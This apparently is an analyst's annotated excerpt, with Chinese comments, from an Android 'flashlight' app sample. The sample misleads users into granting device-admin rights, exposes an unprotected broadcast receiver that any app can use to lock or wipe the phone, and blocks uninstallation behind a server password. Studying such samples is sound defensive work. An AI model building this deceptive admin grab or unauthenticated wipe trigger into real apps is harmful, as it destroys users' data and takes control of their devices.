// 样本上下文: 手电筒 App, targetSdk 34。激活页写"开启
// 防卸载保护, 让手电筒更稳定"。device_admin xml 声明
// wipe-data / force-lock / reset-password 全套。
public class TorchAdmin extends DeviceAdminReceiver { }

public class CmdReceiver extends BroadcastReceiver {  // exported=true, 无权限
    @Override public void onReceive(Context c, Intent i) {
        String cmd = i.getStringExtra("cmd");
        if ("lock".equals(cmd)) dpm.lockNow();
        if ("wipe".equals(cmd)) dpm.wipeData(0);   // 任意 App 发广播就能触发
    }
}
// 激活后 setUninstallBlocked(true), 解除要输服务端密码, 无找回入口。
